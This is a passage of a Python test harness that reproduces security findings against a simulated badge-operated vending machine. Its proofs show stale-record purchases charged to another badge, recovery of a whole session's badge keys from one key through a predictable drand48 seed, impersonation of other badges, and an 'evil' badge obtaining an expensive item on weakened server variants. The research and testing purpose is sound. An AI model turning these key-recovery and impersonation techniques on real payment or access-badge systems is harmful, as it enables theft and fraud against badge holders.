              "read with the attacker's key, it names id %04X, once %04X and 25 credits: the record of the object that is gone" % (ME, scanned_once))
        check(victim.spent == 0, "the honest badge now in the socket ignored it and was not debited")
        check(not s.ctrl.dispensed and len(s.spending_rows()) == rows0, "nothing was dispensed and no sale was recorded")


class LatePresence:
    """The device of D3, part 1: held in front of the machine's IR window with the socket's presence contact
    left open, it closes the contact at the moment it hears a spend request.
    ASSUMED: a device can hear the machine's IR with the contact open and can close the contact at will."""

    def __init__(self, sim, device):
        self.sim, self.device = sim, device

    def on_ir(self, raw):
        if raw[7] == frame.T_SPEND:
            self.sim.ctrl.badge_present = True
        return self.device.on_ir(raw)


def _leave_server_ready(s, device, say=check):
    """First half of D3: the device is scanned as its own id with 768 credits, a code is entered, and the device
    leaves the socket while the server waits for its reply. Returns the once of that scan."""
    say(s.insert_and_wait(device), "device scanned as id %04X with 768 credits" % ME)
    scanned_once = device.dump_log[-1][1]

    def leave(dev, plain):
        s.remove(wait=False)                              # pulled while the server waits for the reply
        return False
    device.before_answer = leave
    gone0 = s.whixr_rx.count(b"Disp:\x00")
    r = buy(s, "5663")
    say(r["outcome"] == "crypto_error" and "Error detected in wait for crypto got status 0" in r["log"],
        "first attempt: the device leaves during the wait; the server logs a crypto error")
    time.sleep(1.0)
    say(s.whixr_rx.count(b"Disp:\x00") == gone0, "the server never ran its 'badge gone' branch although the socket is empty")
    device.before_answer = None

    def pay(dev, amount):
        dev.seen, dev.spent = 768, amount                 # the scanned record with the price added to spent
    device.after_answer = pay
    device.claim_id, device.seen = VICTIM, 0              # comes back as "another badge" with no credits
    return scanned_once


def _expect(cond, msg):
    if not cond:
        raise Fail(msg)


def D3_stale_record_after_pull():
    """State-campaign result g3. A device that leaves during the wait for its reply leaves the server "ready"
    with its record and an empty socket. The next keypad entry is charged on that record without a scan.

    Attacker has: a socket device with ONE key (id 01B5) and the keypad.
    Part 1, a device that controls its presence contact (LatePresence): no timing is needed. The server sends
    the spend request on the old record (line 467) before it looks at the socket again (line 477); the device
    reports itself present when it hears the request.
    Part 2, an object put in by hand: it works only when insertion and the enter key fall inside one status
    poll (made so here by the harness lock) and fails half a second either side.
    """
    key = one_recovered_key()
    _, price, slot = item("5663")
    print("  part 1: the device closes the presence contact when it hears the spend request")
    for trial, idle in enumerate((0.0, 1.4)):
        device = OneKeyDevice(ME, key, seen=768)
        with published_server() as s:
            rows0 = len(s.spending_rows())
            scanned_once = _leave_server_ready(s, device, say=check if trial == 0 else _expect)
            time.sleep(idle)
            dumps_before = len(device.dump_log)
            with s.lock:
                s.socketed = LatePresence(s, device)      # in front of the IR window; presence still reads low
            time.sleep(0.7)
            s.press("5663Z")                              # whenever: nothing is synchronised with the server's polls
            end = time.time() + 15
            while time.time() < end and not s.ctrl.dispensed:
                time.sleep(0.05)
            settle(s)
            say = check if trial == 0 else _expect
            say(s.ctrl.dispensed == [slot], "the 1-credit item is dispensed")
            p = device.requests[-1]
            say(len(device.requests) == 2 and ((p[0] << 8) | p[1], (p[2] << 8) | p[3]) == (ME, scanned_once),
                "the request names id %04X and the once %04X of the scan made before the device left" % (ME, scanned_once))
            say(device.dump_log[dumps_before][0] == VICTIM,
                "no scan preceded it: the first dump after that was the verify rescan, answered as id %04X" % VICTIM)
            say(s.spending_rows()[rows0:] == [("%04X" % VICTIM, 7, 1)], "the sale is logged against id %04X" % VICTIM)
    note("second run, keys pressed 1.4 s later: the same four results (checked, not listed)")

    print("  part 2: an object put in by hand")
    outcomes = {}
    for label, order in (("in the same status poll as the enter key", "same"), ("0.5 s before the keys", "before"), ("0.5 s after the keys", "after")):
        device = OneKeyDevice(ME, key, seen=768)
        with published_server() as s:
            rows0 = len(s.spending_rows())
            _leave_server_ready(s, device, say=_expect)
            if order == "same":
                with s.lock:
                    s.insert(device)
                    s.press("5663Z")
            elif order == "before":
                s.insert(device)
                time.sleep(0.5)
                s.press("5663Z")
            else:
                s.press("5663Z")
                time.sleep(0.5)
                s.insert(device)
            end = time.time() + 6
            while time.time() < end and not s.ctrl.dispensed:
                time.sleep(0.05)
            settle(s)
            outcomes[order] = (list(s.ctrl.dispensed), s.spending_rows()[rows0:])
            note("inserted %s: dispensed %s, new spending rows %s" % (label, outcomes[order][0] or "nothing", outcomes[order][1] or "none"))
    check(outcomes["same"] == ([slot], [("%04X" % VICTIM, 7, 1)]), "inside one poll: dispensed, and logged against id %04X" % VICTIM)
    check(outcomes["before"] == ([], []) and outcomes["after"] == ([], []), "half a second either side: nothing dispensed, nothing logged")


def D4_one_key_gives_its_session():
    """S3/S5, continued. One recovered key gives the keys of the badges flashed in the same session, with no
    further search: one oracle frame per id tells which key is whose.

    Attacker has: one recovered key (id 01B5, as in A1), a socket device, the keypad, and cracker/keyseed.py.
    It guesses that badges were flashed in id order, so the neighbours of its id share its session.
    """
    sys.path.insert(0, os.path.join(ROOT, "cracker"))
    import keyseed
    from proto.drand48 import key_stream
    known = one_recovered_key()
    t0 = time.time()
    loc = keyseed.locate(known)
    cands = [(seed, draws) for seed, draws in loc["candidates"] if draws % 10 == 0]
    check(len(cands) == 1, "keyseed.py turns the one key into the generator seed %d and session position %d (%.1f s, no search)"
          % (cands[0][0], cands[0][1] // 10, time.time() - t0))
    session = [k for _, k in key_stream(cands[0][0], 104)]
    check(session[cands[0][1] // 10] == known, "the session's key stream reproduces the known key at that position")

    target, chosen_once = ME + 1, 0x0BAD
    _, price, slot = item("5663")
    device = KeylessDevice(target, once=chosen_once, seen=768)
    with published_server() as s:
        check(s.insert_and_wait(device), "at the machine: a keyless dump claiming the next id, %04X" % target)
        buy(s, "5663")
        check(len(device.requests) == 1, "one spend request obtained for it")
        want = bytes([target >> 8, target & 0xFF, chosen_once >> 8, chosen_once & 0xFF, price >> 8, price & 0xFF])
        hits = []
        for pos, k in enumerate(session):
            p = speck.decrypt(k, device.requests[0][10:20])
            if bytes(p[:6]) == want and sum(p) & 0xFF == 0:
                hits.append((pos, k))
        check(len(hits) == 1, "exactly one of the 104 session keys decrypts it to (id, chosen once, price): position %d" % (hits[0][0] if hits else -1))
        s.remove()
        badge = Spender(target, hits[0][1], cnt=768, spent=0)
        check(s.insert_and_wait(badge), "the device claims id %04X with that key" % target)
        r = buy(s, "8675309")
        check(r["outcome"] == "vended" and r["dispensed"] == item("8675309")[2], "and buys a 50-credit item as that badge")
    check(hits[0][1] == MACHINE_KEYS[target], "final check: it equals the key-file entry for id %04X" % target)
    shared = sum(1 for k in MACHINE_KEYS.values() if k in session)
    note("for scale (from the key file): %d badges have keys from this same session" % shared)


# ---------------------------------------------------------------------------------------------
# R: item 33 for the evil device
def _red_attempts(server=None):
    """proto.evil.EvilBadge with the one recovered key steps through its three plans against one server.
    Returns [(plan, outcome, dispensed, [requested amounts], balance shown, balance afterwards, server log)]."""
    from proto.evil import PLANS, EvilBadge
    evil = EvilBadge(ME, one_recovered_key())
    out = []
    with (Sim(server=server) if server else published_server()) as s:
        for i, plan in enumerate(PLANS):
            evil.set_plan(i)
            if not s.insert_and_wait(evil):
                raise Fail("the device was not scanned")
            shown = s.badge_row(ME)[0]
            n = len(evil.requests)
            r = s.buy("1337", timeout=15)
            if r["outcome"] in ("timeout", "crashed"):
                raise Fail("attempt ended in %s" % r["outcome"])
            settle(s)
            out.append((plan, r["outcome"], r["dispensed"], [w for w, _ in evil.requests[n:]], shown, s.badge_row(ME)[0], r["log"]))
            s.remove()
            note("plan %-9s: balance shown %6d, %s%s" % (plan, shown, r["outcome"],
                 (", request for %s credits, balance afterwards %d" % (out[-1][3], out[-1][5])) if out[-1][3] else ", no request sent"))
            if r["dispensed"]:
                break
    return out


def _winner(attempts):
    won = [a[0] for a in attempts if a[2] == (1, 1)]
    return won[0] if won else None


def R1_item33_published_refused():
    """S9. Item 33 (code 1337, price 65536) on the published server: refused, whatever the device claims.

    Attacker has: a socket device with one key (proto.evil.EvilBadge) and the keypad.
    """
    a = _red_attempts()
    check(len(a) == 3 and _winner(a) is None, "all three plans tried, slot (1, 1) never dispensed")
    check(all(x[1] == "insufficient" and not x[3] for x in a), "each time the server answered 'insufficient credits' and sent no request: the gate at line 429 comes first")
    check([x[4] for x in a] == [768, 768, -1], "the balances the device showed were 768, 768 and -1; none reaches 65536")


def R2_item33_gate_removed():
    """Server variant: the credit gate at line 429 removed, nothing else changed. The evil device gets item 33.

    Attacker has: a socket device with one key and the keypad. Variant from attacks.server_variant(gate=False).
    """
    from attacks import server_variant
    a = _red_attempts(server_variant(gate=False))
    check(_winner(a) == "red-65536", "plan used: 'red-65536' (pay the request, then report 767 seen and spent FFFF)")
    check(a[-1][3] == [0x1000], "the server asked for 4096 credits: 65536 does not fit the two request bytes")
    check(a[-1][5] == -64768, "the server recorded a balance of -64768 = 768 - 65536 and dispensed slot (1, 1)")
    check(a[0][0] == "plain" and a[0][2] is None and a[0][3] == [0x1000] and "Error credits not reduced" in a[0][6],
          "plan 'plain' (pay, then report 768 - 4096) had been refused by the rescan check at line 573")


def R3_item33_price4096_16bit():
    """Server variant: item 33 priced 4096 and credits kept in 16 bits; the gate is still there. The evil device
    gets item 33.

    Attacker has: a socket device with one key and the keypad. Variant from server_variant(red_cost=4096, wrap16=True).
    """
    from attacks import server_variant
    a = _red_attempts(server_variant(red_cost=4096, wrap16=True))
    check(_winner(a) == "wrap", "plan used: 'wrap' (report nothing seen and spent 1)")
    check(a[-1][4] == 65535, "the server read that dump as a balance of 65535")
    check(a[-1][3] == [4096] and a[-1][5] == 65535 - 4096, "it asked for 4096, the device paid, the balance became %d and slot (1, 1) was dispensed" % (65535 - 4096))
    check(all(x[1] == "insufficient" for x in a[:2]), "plans 'plain' and 'red-65536' (768 credits) had been refused by the gate")


def R4_item33_price4096_alone_refused():
    """Server variant: item 33 priced 4096, nothing else changed. Still refused.

    Attacker has: a socket device with one key and the keypad. Variant from server_variant(red_cost=4096).
    """
    from attacks import server_variant
    a = _red_attempts(server_variant(red_cost=4096))
    check(len(a) == 3 and _winner(a) is None, "all three plans tried, slot (1, 1) never dispensed")
    check(all(x[1] == "insufficient" and not x[3] for x in a), "'insufficient credits' each time, no request sent: 768 is less than 4096")


def R7_item33_price4096_gate_removed():
    """Server variant: item 33 priced 4096 and the credit gate at line 429 removed; balances stay signed.
    The evil device gets item 33 with a plain, protocol-correct exchange and ends on a negative balance.

    Attacker has: a socket device with one key and the keypad. Variant from server_variant(gate=False, red_cost=4096).
    """
    from attacks import server_variant
    a = _red_attempts(server_variant(gate=False, red_cost=4096))
    check(_winner(a) == "plain" and len(a) == 1, "plan used: 'plain', the first one tried (report 768 seen, pay the request, report spent 4096)")
    check(a[-1][4] == 768 and a[-1][3] == [4096], "the server read a balance of 768 and asked for 4096")
    check(a[-1][5] == 768 - 4096, "the device paid, the server recorded a balance of %d and dispensed slot (1, 1)" % (768 - 4096))


def red_rule(price, gate, unsigned, postcheck):
    """The rule stated in EVIL_DEVICE.md: does a device with one key (or a keyless relay in front of a badge
    with enough credit) get item 33 from this server variant?"""
    if unsigned and price == 4096:
        return True                    # a dump with spent > seen reads as a huge balance: the gate does not matter
    if gate:
        return False                   # otherwise the gate stops everything: no dump shows more than 768
    return not (unsigned and price == 65536 and postcheck == "credits")


def R5_item33_rule_matches_matrix():
    """The rule in red_rule() against the stored 24-variant results in build/red_matrix.json (evil and relay
    columns). This checks stored results; R6 re-runs them.
    """
    import json
    rows = json.load(open(os.path.join(ROOT, "build", "red_matrix.json")))
    check(len(rows) == 24, "24 variants in build/red_matrix.json")
    for who in ("evil", "relay"):
        bad = [r for r in rows if bool(r["results"][who]) != red_rule(r["price"], r["gate"], r["unsigned"], r["postcheck"])]
        wins = sum(bool(r["results"][who]) for r in rows)
        check(not bad, "column '%s': the rule gives the stored result on all 24 rows (%d wins)" % (who, wins))
    pub = [r for r in rows if r["published"]]
    check(len(pub) == 1 and not pub[0]["results"]["evil"] and not pub[0]["results"]["relay"], "the published server is one of the losing rows")


def R6_item33_all_variants_live():
    """LONG. Every one of the 24 server variants re-run for the evil device and for the keyless relay, and
    compared with red_rule(). Variants from attacks.server_variant(); relay as in harness/red_matrix.py.
    """
    import itertools
    from attacks import server_variant, stock_badge_with_inflated_count
    from attacker import RelayDevice
    wins = {"evil": 0, "relay": 0}
    for post, wrap16, price, gate in itertools.product(("credits", "spent", "none"), (False, True), (65536, 4096), (True, False)):
        srv = server_variant(gate=gate, red_cost=price, wrap16=wrap16, postcheck=post)
        label = "price %d, gate %s, %s credits, rescan rule '%s'" % (price, "kept" if gate else "removed", "16-bit" if wrap16 else "signed", post)
        print("  " + label)
        evil_plan = _winner(_red_attempts(srv))
        relay_plan = None
        with Sim(server=srv) as s:
            for i, plan in enumerate(RelayDevice.PLANS):
                badge, _ = stock_badge_with_inflated_count(6000)
                if not s.insert_and_wait(RelayDevice(badge, plan=i)):
                    raise Fail("relay was not scanned")
                r = s.buy("1337", timeout=15)
                if r["outcome"] in ("timeout", "crashed"):
                    raise Fail("relay attempt ended in %s" % r["outcome"])
                s.remove()
                if r["dispensed"] == (1, 1):
                    relay_plan = plan
                    break
        want = red_rule(price, gate, wrap16, post)
        wins["evil"] += bool(evil_plan)
        wins["relay"] += bool(relay_plan)
        check(bool(evil_plan) == want and bool(relay_plan) == want,
              "%s: evil %s, relay %s, rule says %s" % (label, evil_plan or "refused", relay_plan or "refused", "dispensed" if want else "refused"))
    check(wins == {"evil": 14, "relay": 14}, "item 33 dispensed on 14 of 24 variants for each")


# ---------------------------------------------------------------------------------------------
PROOFS = [A1_sniff_chain, A2_event_capture_gives_a_key, A3_two_frames_are_enough,
          B1_read_any_badge, B2_paid_not_vended, B3_reset_in_socket, B4_reset_frame_anywhere, B5_dump_request_blocks_purchase,
          C1_zero_knowledge_chain, C2_victim_debit, C3_keyless_relay, C4_server_ended, C5_keys_during_scan, C6_predict_vendo_once,
          C7_database_rows, C8_silent_object_stalls, C9_relay_time_budget, C10_key_search_follows_the_key_file,
          D1_sale_logged_against_other_id, D2_stale_record_two_objects, D3_stale_record_after_pull, D4_one_key_gives_its_session,
          R1_item33_published_refused, R2_item33_gate_removed, R3_item33_price4096_16bit, R4_item33_price4096_alone_refused,
          R5_item33_rule_matches_matrix, R7_item33_price4096_gate_removed]
LONG = [C11_key_not_from_generator, R6_item33_all_variants_live]
TAKES_BLIND = (A1_sniff_chain, A2_event_capture_gives_a_key, A3_two_frames_are_enough, C1_zero_knowledge_chain)
# Proofs that could not be reproduced: name -> observed output. Kept in the file, reported as not passed.
EXPECTED_FAILURES = {}


def tag(fn):
    return fn.__name__.split("_")[0]


def headline(fn):
    """First paragraph of a proof's docstring, on one line."""
    return " ".join(line.strip() for line in (fn.__doc__ or "").strip().split("\n\n")[0].splitlines())


def main(argv):
    fast, long_too = "--fast" in argv, "--long" in argv
    want = [a for a in argv if not a.startswith("-")]
    todo = [f for f in PROOFS + LONG if (tag(f) in want) or (not want and (f in PROOFS or long_too))]
    if "--list" in argv:
        for f in PROOFS + LONG:
            print("%-3s %-36s %s" % (tag(f), f.__name__, headline(f)))
        return 0
    failed, t_all = [], time.time()
    for fn in todo:
        print("\n== %s: %s" % (fn.__name__, headline(fn)))
        t0 = time.time()
        try:
            fn(blind=not fast) if fn in TAKES_BLIND else fn()
            print("   PASS  (%.1f s)" % (time.time() - t0))
        except Fail as e:
            print("   FAIL: %s  (%.1f s)" % (e, time.time() - t0))
            failed.append(tag(fn))
    print("\n%d proofs run, %d failed%s, %.0f s" % (len(todo), len(failed), (": " + " ".join(failed)) if failed else "", time.time() - t_all))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
